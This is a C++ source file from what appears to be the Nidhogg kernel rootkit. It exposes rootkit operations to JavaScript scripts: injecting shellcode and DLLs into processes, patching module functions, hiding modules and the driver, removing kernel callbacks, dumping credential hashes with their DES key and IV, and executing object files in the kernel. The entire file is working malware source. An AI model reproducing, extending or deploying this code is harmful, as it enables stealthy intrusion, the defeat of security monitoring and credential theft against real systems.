#include "pch.h"
#include "ScriptBindingsExtended.h"
#include "ScriptEngine.h"
#include "MemoryHandler.h"
#include "AntiAnalysisHandler.h"
#include "MemoryAllocator.hpp"
#include "NofLoader.h"
#include "NofApi.h"
#include "NofApiResults.h"
#include "NofApiAdvanced.h"
#include "MemoryHelper.h"

namespace {
	constexpr ULONG MAX_SCRIPT_BINARY = 64 * 1024;

	NTSTATUS SafeInvoke(NTSTATUS(*operation)(void*), void* opaque) {
		__try {
			return operation(opaque);
		}
		__except (EXCEPTION_EXECUTE_HANDLER) {
			return GetExceptionCode();
		}
	}

	bool GetNumber(JSContext* ctx, JSValue object, const char* name, ULONG& result) {
		JSValue value = JS_GetPropertyStr(ctx, object, name);
		if (JS_IsException(value) || !JS_IsNumber(ctx, value))
			return false;
		double number = 0;
		uint32_t converted = 0;
		if (JS_ToNumber(ctx, &number, value) || JS_ToUint32(ctx, &converted, value) ||
			number != static_cast<double>(converted))
			return false;
		result = converted;
		return true;
	}

	bool GetBool(JSContext* ctx, JSValue object, const char* name, bool& result) {
		JSValue value = JS_GetPropertyStr(ctx, object, name);
		if (JS_IsException(value) || !JS_IsBool(value))
			return false;
		result = value == JS_TRUE;
		return true;
	}

	bool GetAnsi(JSContext* ctx, JSValue object, const char* name, CHAR* result, SIZE_T capacity) {
		JSValue value = JS_GetPropertyStr(ctx, object, name);
		if (JS_IsException(value) || !JS_IsString(ctx, value))
			return false;
		JSCStringBuf buffer{};
		size_t length = 0;
		const char* text = JS_ToCStringLen(ctx, &length, value, &buffer);
		if (!text || length == 0 || length >= capacity || memchr(text, 0, length))
			return false;
		if (!NT_SUCCESS(CopyKernelBuffer(result, capacity, text, length)))
			return false;
		result[length] = 0;
		return true;
	}

	bool GetWide(JSContext* ctx, JSValue object, const char* name, WCHAR* result, SIZE_T capacity) {
		JSValue value = JS_GetPropertyStr(ctx, object, name);
		if (JS_IsException(value) || !JS_IsString(ctx, value))
			return false;
		JSCStringBuf buffer{};
		size_t length = 0;
		const char* text = JS_ToCStringLen(ctx, &length, value, &buffer);
		if (!text || length == 0 || length > MAXUSHORT || memchr(text, 0, length))
			return false;
		ULONG written = 0;
		if (!NT_SUCCESS(RtlUTF8ToUnicodeN(result, static_cast<ULONG>((capacity - 1) * sizeof(WCHAR)),
			&written, text, static_cast<ULONG>(length))) || written == 0)
			return false;
		result[written / sizeof(WCHAR)] = 0;
		return true;
	}

	/*
	 * Description: Copies a typed array into a bounded kernel buffer while rooting the array.
	 * Parameters: ctx - JavaScript context; object - argument object; name - property name;
	 *             bytes and length - copied result; optional - allow a missing or empty array.
	 * Returns: Whether the property was valid and copied.
	 */
	bool GetBytes(JSContext* ctx, JSValue object, const char* name,
		MemoryAllocator<PUCHAR>& bytes, ULONG& length, bool optional = false) {
		JSGCRef arrayRef{};
		JSValue* array = JS_PushGCRef(ctx, &arrayRef);
		*array = JS_GetPropertyStr(ctx, object, name);
		bool valid = false;
		if (optional && JS_IsUndefined(*array)) {
			length = 0;
			valid = true;
		}
		else if (!JS_IsException(*array) && JS_GetClassID(ctx, *array) == JS_CLASS_UINT8_ARRAY) {
			JSValue size = JS_GetPropertyStr(ctx, *array, "length");
			double number = 0;
			if (!JS_IsException(size) && !JS_ToNumber(ctx, &number, size) &&
				number >= 0 && number <= MAX_SCRIPT_BINARY &&
				(optional || number != 0) &&
				number == static_cast<double>(static_cast<ULONG>(number))) {
				const ULONG converted = static_cast<ULONG>(number);
				length = converted;
				valid = !length || bytes.Alloc(length);
				for (ULONG i = 0; i < length && valid; ++i) {
					JSValue item = JS_GetPropertyUint32(ctx, *array, i);
					uint32_t byte = 0;
					if (JS_IsException(item) || !JS_IsNumber(ctx, item) ||
						JS_ToUint32(ctx, &byte, item) || byte > 0xFF)
						valid = false;
					else
						bytes.Get()[i] = static_cast<UCHAR>(byte);
				}
			}
		}
		JS_PopGCRef(ctx, &arrayRef);
		return valid;
	}

	bool GetKernelAddress(JSContext* ctx, JSValue object, const char* name, ULONG64& address) {
		CHAR text[19]{};
		if (!GetAnsi(ctx, object, name, text, sizeof(text)))
			return false;
		const CHAR* digit = text;
		if (digit[0] == '0' && (digit[1] == 'x' || digit[1] == 'X'))
			digit += 2;
		if (!*digit)
			return false;
		ULONG64 value = 0;
		for (; *digit; ++digit) {
			ULONG nibble = 0;
			if (*digit >= '0' && *digit <= '9') nibble = *digit - '0';
			else if (*digit >= 'a' && *digit <= 'f') nibble = *digit - 'a' + 10;
			else if (*digit >= 'A' && *digit <= 'F') nibble = *digit - 'A' + 10;
			else return false;
			if (value > (MAXULONGLONG >> 4)) return false;
			value = (value << 4) | nibble;
		}
		if (!IsValidKmMemory(value)) return false;
		address = value;
		return true;
	}

	JSValue Result(JSContext* ctx, NTSTATUS status) {
		if (ScriptDeadlineExceeded())
			return JS_ThrowInternalError(ctx, "script deadline exceeded");
		if (!NT_SUCCESS(status))
			return JS_ThrowInternalError(ctx, "Nidhogg operation failed: 0x%08X", status);
		return JS_TRUE;
	}

	/*
	 * Description: Adds a hexadecimal string to a rooted JavaScript object.
	 * Parameters: ctx - JavaScript context; object - rooted destination; name - property name;
	 *             data and length - bytes to encode.
	 * Returns: Whether the property was set without a JavaScript exception.
	 */
	bool PutHex(JSContext* ctx, JSValue* object, const char* name, const void* data, SIZE_T length) {
		constexpr CHAR digits[] = "0123456789abcdef";
		if (length > MAX_SCRIPT_BINARY)
			return false;
		MemoryAllocator<PCHAR> hex;
		if (length && !hex.Alloc(length * 2 + 1))
			return false;
		for (SIZE_T i = 0; i < length; ++i) {
			const UCHAR value = static_cast<const UCHAR*>(data)[i];
			hex.Get()[i * 2] = digits[value >> 4];
			hex.Get()[i * 2 + 1] = digits[value & 0xF];
		}
		const JSValue string = JS_NewStringLen(ctx, length ? hex.Get() : "", length * 2);
		return !JS_IsException(string) && !JS_IsException(JS_SetPropertyStr(ctx, *object, name, string));
	}

	JSValue DumpCredentials(JSContext* ctx) {
		NofApiCredentialResult request{ {sizeof(NofApiCredentialResult), NIDHOGG_NOF_API_VERSION} };
		NTSTATUS status = nidhogg$DumpCredentials(&request);
		if (status != STATUS_BUFFER_TOO_SMALL)
			return Result(ctx, status);
		if (request.Required > MAX_SCRIPT_BINARY)
			return JS_ThrowRangeError(ctx, "credential result exceeds limit");
		MemoryAllocator<PUCHAR> data;
		if (!data.Alloc(request.Required)) return JS_ThrowOutOfMemory(ctx);
		struct SensitiveBuffer {
			PUCHAR Data;
			ULONG Size;
			~SensitiveBuffer() { RtlSecureZeroMemory(Data, Size); }
		} sensitive{ data.Get(), request.Required };
		request.Buffer = data.Get();
		request.Capacity = request.Required;
		status = nidhogg$DumpCredentials(&request);
		if (!NT_SUCCESS(status)) return Result(ctx, status);
		if (request.Required < FIELD_OFFSET(NofApiCredentialBlob, Credentials))
			return JS_ThrowInternalError(ctx, "invalid credential result");
		auto blob = reinterpret_cast<const NofApiCredentialBlob*>(data.Get());
		SIZE_T recordBytes = FIELD_OFFSET(NofApiCredentialBlob, Credentials) +
			static_cast<SIZE_T>(blob->Count) * sizeof(NofApiCredentialEntry);
		if (blob->Version != NIDHOGG_NOF_API_VERSION || blob->Count == 0 ||
			blob->Count > 32 || recordBytes > request.Required ||
			blob->DesKeyOffset > request.Required || blob->DesKeySize > request.Required - blob->DesKeyOffset ||
			blob->IvOffset > request.Required || blob->IvSize > request.Required - blob->IvOffset)
			return JS_ThrowInternalError(ctx, "invalid credential result");
		JSGCRef objectRef{}, arrayRef{};
		JSValue* object = JS_PushGCRef(ctx, &objectRef);
		*object = JS_NewObject(ctx);
		JSValue* array = JS_PushGCRef(ctx, &arrayRef);
		*array = JS_NewArray(ctx, static_cast<int>(blob->Count));
		bool valid = !JS_IsException(*object) && !JS_IsException(*array) &&
			PutHex(ctx, object, "desKeyHex", data.Get() + blob->DesKeyOffset, blob->DesKeySize) &&
			PutHex(ctx, object, "ivHex", data.Get() + blob->IvOffset, blob->IvSize);
		for (ULONG index = 0; index < blob->Count && valid; ++index) {
			const auto& entry = blob->Credentials[index];
			if (entry.UsernameOffset > request.Required || entry.UsernameSize > request.Required - entry.UsernameOffset ||
				entry.DomainOffset > request.Required || entry.DomainSize > request.Required - entry.DomainOffset ||
				entry.EncryptedHashOffset > request.Required || entry.EncryptedHashSize > request.Required - entry.EncryptedHashOffset) {
				valid = false;
				break;
			}
			JSGCRef itemRef{};
			JSValue* item = JS_PushGCRef(ctx, &itemRef);
			*item = JS_NewObject(ctx);
			valid = !JS_IsException(*item) &&
				PutHex(ctx, item, "usernameUtf16Hex", data.Get() + entry.UsernameOffset, entry.UsernameSize) &&
				PutHex(ctx, item, "domainUtf16Hex", data.Get() + entry.DomainOffset, entry.DomainSize) &&
				PutHex(ctx, item, "encryptedHashHex", data.Get() + entry.EncryptedHashOffset, entry.EncryptedHashSize) &&
				!JS_IsException(JS_SetPropertyUint32(ctx, *array, index, *item));
			JS_PopGCRef(ctx, &itemRef);
		}
		if (valid) valid = !JS_IsException(JS_SetPropertyStr(ctx, *object, "credentials", *array));
		JSValue output = valid ? *object : JS_EXCEPTION;
		JS_PopGCRef(ctx, &arrayRef);
		JS_PopGCRef(ctx, &objectRef);
		return valid ? output : JS_ThrowInternalError(ctx, "invalid credential result");
	}
}

/*
 * Description: Dispatches extended JavaScript methods using a GC-updated argument slot.
 * Parameters: ctx - JavaScript context; device - driver device; method - requested method;
 *             argument - rooted JavaScript argument slot.
 * Returns: The method result or a JavaScript exception.
 */
JSValue ScriptBindingsExtended(JSContext* ctx, PDEVICE_OBJECT device,
	MquickjsNidhoggMethod method, const JSValue* argument) {
	if (method != MQUICKJS_NIDHOGG_PATCH_MODULE &&
		method != MQUICKJS_NIDHOGG_INJECT_SHELLCODE &&
		method != MQUICKJS_NIDHOGG_INJECT_DLL &&
		method != MQUICKJS_NIDHOGG_HIDE_RESTORE_MODULE &&
		method != MQUICKJS_NIDHOGG_HIDE_UNHIDE_DRIVER &&
		method != MQUICKJS_NIDHOGG_DUMP_CREDENTIALS &&
		method != MQUICKJS_NIDHOGG_REMOVE_RESTORE_CALLBACK &&
		method != MQUICKJS_NIDHOGG_EXEC_NOF)
		return JS_UNDEFINED;
	if (!argument)
		return JS_ThrowTypeError(ctx, "missing Nidhogg method argument");
	if (ScriptDeadlineExceeded())
		return JS_ThrowInternalError(ctx, "script deadline exceeded");
	if (!NidhoggMemoryHandler || !NidhoggAntiAnalysisHandler)
		return JS_ThrowInternalError(ctx, "Nidhogg handler unavailable");
	switch (method) {
	case MQUICKJS_NIDHOGG_PATCH_MODULE: {
		NofPatchModuleRequest patch{ {sizeof(patch), NIDHOGG_NOF_API_VERSION} };
		MemoryAllocator<PUCHAR> bytes;
		ULONG length = 0;
		if (!Features.FunctionPatching || !GetNumber(ctx, *argument, "pid", patch.Pid) ||
			!GetWide(ctx, *argument, "moduleName", patch.ModuleName, MAX_PATH) ||
			!GetAnsi(ctx, *argument, "functionName", patch.FunctionName, MAX_PATH) ||
			!GetBytes(ctx, *argument, "patch", bytes, length))
			return JS_ThrowTypeError(ctx, "invalid patchModule arguments or unavailable feature");
		patch.Patch = bytes.Get();
		patch.PatchLength = length;
		return Result(ctx, NofPatchModule(&patch));
	}
	case MQUICKJS_NIDHOGG_INJECT_DLL: {
		NofInjectDllRequest info{ {sizeof(info), NIDHOGG_NOF_API_VERSION} };
		ULONG type = 0;
		if (!GetNumber(ctx, *argument, "pid", info.Pid) ||
			!GetNumber(ctx, *argument, "type", type) || type > 1 ||
			!GetAnsi(ctx, *argument, "dllPath", info.DllPath, MAX_PATH_COPY))
			return JS_ThrowTypeError(ctx, "invalid injectDll arguments");
		info.Type = type;
		if (type == static_cast<ULONG>(InjectionType::APCInjection) && !Features.ApcInjection)
			return JS_ThrowInternalError(ctx, "APC injection feature unavailable");
		return Result(ctx, NofInjectDll(&info));
	}
	case MQUICKJS_NIDHOGG_HIDE_RESTORE_MODULE: {
		NofHideRestoreModuleRequest info{ {sizeof(info), NIDHOGG_NOF_API_VERSION} };
		bool hide = false;
		if (!Features.ModuleHiding || !GetNumber(ctx, *argument, "pid", info.Pid) ||
			!GetBool(ctx, *argument, "enabled", hide) ||
			!GetWide(ctx, *argument, "moduleName", info.ModuleName, MAX_PATH))
			return JS_ThrowTypeError(ctx, "invalid hideRestoreModule arguments or unavailable feature");
		info.Enabled = hide;
		return Result(ctx, NofHideRestoreModule(&info));
	}
	case MQUICKJS_NIDHOGG_HIDE_UNHIDE_DRIVER: {
		NofHideUnhideDriverRequest request{ {sizeof(request), NIDHOGG_NOF_API_VERSION} };
		bool hide = false;
		if (!GetBool(ctx, *argument, "enabled", hide) ||
			!GetWide(ctx, *argument, "driverName", request.DriverName, MAX_PATH))
			return JS_ThrowTypeError(ctx, "invalid hideUnhideDriver arguments");
		request.Enabled = hide;
		return Result(ctx, NofHideUnhideDriver(&request));
	}
	case MQUICKJS_NIDHOGG_REMOVE_RESTORE_CALLBACK: {
		NofRemoveRestoreCallbackRequest info{ {sizeof(info), NIDHOGG_NOF_API_VERSION} };
		ULONG type = 0;
		bool remove = false;
		if (!GetNumber(ctx, *argument, "type", type) || type > CmRegistryType ||
			!GetBool(ctx, *argument, "remove", remove) ||
			!GetKernelAddress(ctx, *argument, "callbackAddress", info.CallbackAddress))
			return JS_ThrowTypeError(ctx, "invalid removeRestoreCallback arguments");
		info.Type = type;
		info.Remove = remove;
		return Result(ctx, NofRemoveRestoreCallback(&info));
	}
	case MQUICKJS_NIDHOGG_INJECT_SHELLCODE: {
		NofInjectShellcodeRequest info{ {sizeof(info), NIDHOGG_NOF_API_VERSION} };
		MemoryAllocator<PUCHAR> bytes;
		ULONG length = 0, type = 0;
		if (!JS_IsUndefined(JS_GetPropertyStr(ctx, *argument, "parameter1")) ||
			!JS_IsUndefined(JS_GetPropertyStr(ctx, *argument, "parameter2")) ||
			!JS_IsUndefined(JS_GetPropertyStr(ctx, *argument, "parameter3")))
			return JS_ThrowTypeError(ctx, "shellcode parameters are unavailable");
		if (!GetNumber(ctx, *argument, "pid", info.Pid) ||
			!GetNumber(ctx, *argument, "type", type) || type > 1 ||
			!GetBytes(ctx, *argument, "shellcode", bytes, length))
			return JS_ThrowTypeError(ctx, "invalid injectShellcode arguments");
		if (type == static_cast<ULONG>(InjectionType::APCInjection) && !Features.ApcInjection)
			return JS_ThrowInternalError(ctx, "APC injection feature unavailable");
		info.Type = type;
		info.Shellcode = bytes.Get();
		info.ShellcodeLength = length;
		return Result(ctx, NofInjectShellcode(&info));
	}
	case MQUICKJS_NIDHOGG_DUMP_CREDENTIALS:
		return DumpCredentials(ctx);
	case MQUICKJS_NIDHOGG_EXEC_NOF: {
		IoctlCoff info{};
		MemoryAllocator<PUCHAR> data;
		MemoryAllocator<PUCHAR> parameter;
		ULONG dataLength = 0, parameterLength = 0;
		if (!Features.NofExecution ||
			!GetAnsi(ctx, *argument, "entryName", info.EntryName, MAX_PATH_COPY) ||
			!GetBytes(ctx, *argument, "data", data, dataLength) ||
			!GetBytes(ctx, *argument, "parameter", parameter, parameterLength, true))
			return JS_ThrowTypeError(ctx, "invalid execNof arguments or unavailable feature");
		if (dataLength < sizeof(COFF_FILE_HEADER))
			return JS_ThrowTypeError(ctx, "NOF data is too short");
		const auto* header = reinterpret_cast<const COFF_FILE_HEADER*>(data.Get());
		if (header->NumberOfSections == 0 ||
			header->NumberOfSections >
				(dataLength - sizeof(COFF_FILE_HEADER)) / sizeof(COFF_SECTION) ||
			header->PointerToSymbolTable >= dataLength)
			return JS_ThrowTypeError(ctx, "invalid NOF header");
		info.Data = data.Get();
		info.DataSize = dataLength;
		info.Parameter = parameter.Get();
		info.ParameterSize = parameterLength;
		return Result(ctx, NofApiCallIoctl(device, IOCTL_EXEC_NOF, &info, sizeof(info)));
	}
	default:
		return JS_UNDEFINED;
	}
}
